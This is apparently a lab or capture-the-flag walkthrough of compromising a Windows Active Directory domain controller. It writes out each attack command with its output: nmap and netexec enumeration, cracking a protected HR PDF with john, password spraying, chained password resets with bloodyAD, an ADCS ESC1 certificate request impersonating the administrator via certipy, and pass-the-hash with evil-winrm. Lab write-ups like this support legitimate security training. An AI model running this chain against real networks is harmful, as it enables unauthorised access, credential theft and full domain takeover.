
```bash
nmap -sC -sV -A 10.1.162.36 -T4
```

```bash
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-16 04:37 -0500
Nmap scan report for 10.1.162.36
Host is up (0.28s latency).
Not shown: 987 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-16 09:38:05Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T19:06:24
|_Not valid after:  2027-12-07T19:06:24
|_ssl-date: 2026-12-16T09:39:20+00:00; -1s from scanner time.
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-16T09:39:20+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T19:06:24
|_Not valid after:  2027-12-07T19:06:24
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T19:06:24
|_Not valid after:  2027-12-07T19:06:24
|_ssl-date: 2026-12-16T09:39:20+00:00; -1s from scanner time.
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T19:06:24
|_Not valid after:  2027-12-07T19:06:24
|_ssl-date: 2026-12-16T09:39:20+00:00; -1s from scanner time.
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-16T09:39:20+00:00; -1s from scanner time.
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Not valid before: 2026-12-06T19:15:23
|_Not valid after:  2027-06-07T19:15:23
| rdp-ntlm-info: 
|   Target_Name: WELCOME
|   NetBIOS_Domain_Name: WELCOME
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: WELCOME.local
|   DNS_Computer_Name: DC01.WELCOME.local
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-16T09:39:01+00:00
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
Network Distance: 3 hops
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
| smb2-time: 
|   date: 2026-12-16T09:39:02
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required

TRACEROUTE (using port 445/tcp)
HOP RTT       ADDRESS
1   278.66 ms 10.200.0.1
2   ...
3   280.55 ms 10.1.162.36

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 101.12 seconds
```

Generating the host files for the targeted IP to add to etc/hosts 

```bash
nxc smb 10.1.162.36 -u 'e.hills' -p 'Il0vemyj0b2025!' --generate-hosts-file hosts.txt
```

Smb shares to observe the access permission of my current credentials 

```bash
nxc smb WELCOME.local -u 'e.hills' -p 'Il0vemyj0b2025!' --shares 
```

<img width="1287" height="281" alt="image" src="https://github.com/user-attachments/assets/942b3d56-c701-4aa2-bc09-4193d757f717" />


Checking the Users in the AD from the e.hills username 

```bash
nxc ldap WELCOME.local -u 'e.hills' -p 'Il0vemyj0b2025!' --users 
```

![[Pasted image 20261216162451.png]]

getting users to a text file 

```bash
nxc ldap WELCOME.local -u 'e.hills' -p 'Il0vemyj0b2025!' --users-export output.txt
```

![[Pasted image 20261216223615.png]]

Since we have Read permission for HR for our credentials "e.hills" "Il0vemyj0b2025!" establishing a smb client connection to e.hills HR.

```bash
smbclient //10.1.162.36/"Human Resources" -U e.hills%'Il0vemyj0b2025!'
```


![[Pasted image 20261216230714.png]]

There are some PDF file form the HR so downloading all the files in HR for review 

![[Pasted image 20261217162331.png]]

get all using mget *

![[Pasted image 20261216231455.png]]

downloaded files 

![[Pasted image 20261216232902.png]]

There are five files in the HR folder but 4 are accessible and the 5th file is locked so Cracking the hash with john to access the pdf since i didn't find anything useful from other PDF files.

![[Pasted image 20261216232819.png]]

we got the password by cracking it using john 

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt pdf.hash
```

Inside the pdf there is default password for users so i tried password spraying against all users 

![[Pasted image 20261216233149.png]]

password sprayed against all users and found a.harris password so checking the shares of the user 

```bash
nxc smb WELCOME.local -u 'a.harris' -p 'Welcome2025!@' --shares
```

![[Pasted image 20261216234043.png]]

Evil-winrm access for the harris

![[Pasted image 20261216234733.png]]

getting the user.txt 

![[Pasted image 20261216235207.png]]

we got the user.txt and cat and the flag 

listing all the privileges of a.harris

```bash
whoami /priv
```

![[Pasted image 20261216235557.png]]

Blood-Hound loot collection of the target ( i use bloodhound-python u can use nxc or Bloodyad or rust hound depends on ur choice )

```bash
bloodhound-python -d WELCOME.local -u 'e.hills' -p 'Il0vemyj0b2025!' -ns 10.1.162.36 -c All --zip 
```

![[Pasted image 20261216164055.png]]

Domain admins on bloodhound 

![[Pasted image 20261216164826.png]]


Also the out current user doesn't show any outbound object controls

![[Pasted image 20261216193206.png]]

Since we have full access to A.HARRIS we can use his account to change the password of I.PARK cuz we have generic all access. i used Bloodyad to change the password 


![[Pasted image 20261216235902.png]]


changing the password of park using Bloodyad

```bash
bloodyad -u 'a.harris' -p 'Welcome2025!@' -d WELCOME.local -i 10.1.162.36 set password 'I.PARK@WELCOME.LOCAL' 'pwned123!'
[+] Password changed successfully!
```

![[Pasted image 20261217001225.png]]

shares of the user 

![[Pasted image 20261217002118.png]]

Out-Bound shares of I.PARK

![[Pasted image 20261217002405.png]]

Changing the password of SVC_CA using I.PARK and Bloodyad 

```bash
bloodyad -u 'I.PARK' -p 'pwned123!' -d WELCOME.local -i 10.1.162.36 set password 'SVC_CA@WELCOME.LOCAL' 'pwned123!'
```

![[Pasted image 20261217002631.png]]

checking shares to check the permissions that i have on the users

```bash
nxc smb WELCOME.local -u 'SVC_CA' -p 'pwned123!' --shares
```

![[Pasted image 20261217002930.png]]

Checking for RDP access using netexec 

![[Pasted image 20261217003747.png]]

checking for ADCS

```bash
xypher@kali:~/Desktop/hacksmarter/welcome/lab$ nxc ldap "WELCOME.local" -u 'SVC_CA' -p 'pwned123!' -M certipy-find
```

```bash
xypher@kali:~/Desktop/hacksmarter/welcome/lab$ nxc ldap "WELCOME.local" -u 'SVC_CA' -p 'pwned123!' -M certipy-find
LDAP          10.1.162.36     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:WELCOME.local) (signing:None) (channel binding:Never) 
LDAP          10.1.162.36     389    DC01             [+] WELCOME.local\SVC_CA:pwned123! 
CERTIPY-...   10.1.162.36     389    DC01             Certificate Authorities
CERTIPY-...   10.1.162.36     389    DC01               0
CERTIPY-...   10.1.162.36     389    DC01                 CA Name                             : WELCOME-CA
CERTIPY-...   10.1.162.36     389    DC01                 DNS Name                            : DC01.WELCOME.local
CERTIPY-...   10.1.162.36     389    DC01                 Certificate Subject                 : CN=WELCOME-CA, DC=WELCOME, DC=local
CERTIPY-...   10.1.162.36     389    DC01                 Certificate Serial Number           : 6E7A025A45F4E6A14E1F08B77737AFD9
CERTIPY-...   10.1.162.36     389    DC01                 Certificate Validity Start          : 2025-09-13 16:39:33+00:00
CERTIPY-...   10.1.162.36     389    DC01                 Certificate Validity End            : 2030-09-13 16:49:33+00:00
CERTIPY-...   10.1.162.36     389    DC01                 Web Enrollment
CERTIPY-...   10.1.162.36     389    DC01                   HTTP
CERTIPY-...   10.1.162.36     389    DC01                     Enabled                         : False
CERTIPY-...   10.1.162.36     389    DC01                   HTTPS
CERTIPY-...   10.1.162.36     389    DC01                     Enabled                         : False
CERTIPY-...   10.1.162.36     389    DC01                 User Specified SAN                  : Disabled
CERTIPY-...   10.1.162.36     389    DC01                 Request Disposition                 : Issue
CERTIPY-...   10.1.162.36     389    DC01                 Enforce Encryption for Requests     : Enabled
CERTIPY-...   10.1.162.36     389    DC01                 Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
CERTIPY-...   10.1.162.36     389    DC01                 Permissions
CERTIPY-...   10.1.162.36     389    DC01                   Owner                             : WELCOME.LOCAL\Administrators
CERTIPY-...   10.1.162.36     389    DC01                   Access Rights
CERTIPY-...   10.1.162.36     389    DC01                     ManageCa                        : WELCOME.LOCAL\Administrators
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                     ManageCertificates              : WELCOME.LOCAL\Administrators
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                     Enroll                          : WELCOME.LOCAL\Authenticated Users
CERTIPY-...   10.1.162.36     389    DC01             Certificate Templates
CERTIPY-...   10.1.162.36     389    DC01               0
CERTIPY-...   10.1.162.36     389    DC01                 Template Name                       : Welcome-Template
CERTIPY-...   10.1.162.36     389    DC01                 Display Name                        : Welcome-Template
CERTIPY-...   10.1.162.36     389    DC01                 Certificate Authorities             : WELCOME-CA
CERTIPY-...   10.1.162.36     389    DC01                 Enabled                             : True
CERTIPY-...   10.1.162.36     389    DC01                 Client Authentication               : True
CERTIPY-...   10.1.162.36     389    DC01                 Enrollment Agent                    : False
CERTIPY-...   10.1.162.36     389    DC01                 Any Purpose                         : False
CERTIPY-...   10.1.162.36     389    DC01                 Enrollee Supplies Subject           : True
CERTIPY-...   10.1.162.36     389    DC01                 Certificate Name Flag               : EnrolleeSuppliesSubject
CERTIPY-...   10.1.162.36     389    DC01                 Enrollment Flag                     : PublishToDs
CERTIPY-...   10.1.162.36     389    DC01                 Extended Key Usage                  : Server Authentication
CERTIPY-...   10.1.162.36     389    DC01                                                       Client Authentication
CERTIPY-...   10.1.162.36     389    DC01                 Requires Manager Approval           : False
CERTIPY-...   10.1.162.36     389    DC01                 Requires Key Archival               : False
CERTIPY-...   10.1.162.36     389    DC01                 Authorized Signatures Required      : 0
CERTIPY-...   10.1.162.36     389    DC01                 Schema Version                      : 2
CERTIPY-...   10.1.162.36     389    DC01                 Validity Period                     : 1 year
CERTIPY-...   10.1.162.36     389    DC01                 Renewal Period                      : 6 weeks
CERTIPY-...   10.1.162.36     389    DC01                 Minimum RSA Key Length              : 2048
CERTIPY-...   10.1.162.36     389    DC01                 Template Created                    : 2025-09-14T03:12:52+00:00
CERTIPY-...   10.1.162.36     389    DC01                 Template Last Modified              : 2025-10-30T02:19:35+00:00
CERTIPY-...   10.1.162.36     389    DC01                 Permissions
CERTIPY-...   10.1.162.36     389    DC01                   Enrollment Permissions
CERTIPY-...   10.1.162.36     389    DC01                     Enrollment Rights               : WELCOME.LOCAL\svc ca
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                   Object Control Permissions
CERTIPY-...   10.1.162.36     389    DC01                     Owner                           : WELCOME.LOCAL\Administrator
CERTIPY-...   10.1.162.36     389    DC01                     Full Control Principals         : WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                     Write Owner Principals          : WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                     Write Dacl Principals           : WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                     Write Property Enroll           : WELCOME.LOCAL\Domain Admins
CERTIPY-...   10.1.162.36     389    DC01                                                       WELCOME.LOCAL\Enterprise Admins
CERTIPY-...   10.1.162.36     389    DC01                 [+] User Enrollable Principals      : WELCOME.LOCAL\svc ca
CERTIPY-...   10.1.162.36     389    DC01                 [!] Vulnerabilities
CERTIPY-...   10.1.162.36     389    DC01                   ESC1                              : Enrollee supplies subject and template allows client authentication.
CERTIPY-...   10.1.162.36     389    DC01                   ESC17                             : Enrollee supplies subject and template allows server authentication.
CERTIPY-...   10.1.162.36     389    DC01                 [*] Remarks
CERTIPY-...   10.1.162.36     389    DC01                   ESC17                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details
```

exploiting the ESC1 

```bash 
certipy-ad req -u 'SVC_CA@WELCOME.LOCAL' -p 'pwned123!' -dc-ip 10.1.162.36 -target 10.1.162.36 -ca 'WELCOME-CA' -template 'Welcome-Template' -upn 'administrator@welcome.local' -sid 'S-1-5-21-141921413-1529318470-1830575104-1112'
```

![[Pasted image 20261217011312.png]]

authenticating the cert  

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.1.162.36 
```

![[Pasted image 20261217011628.png]]

first is LM hash 
so make sure to pass the second hash called NTLM hash to access 

passing the hash using evil-winRM

```bash 
evil-winrm -u 'SVC_CA' -H '0cf1b799460a39c852068b7c0574677a' -i WELCOME.local
```

also we can use nxc

```bash
nxc winrm dc01.welcome.local -u administrator -H put-your-hash-here
```

![[Pasted image 20261217012412.png]]

## **FULLY Compromised the admin** 

![[Pasted image 20261217163641.png]]

## Compromised the full domain 


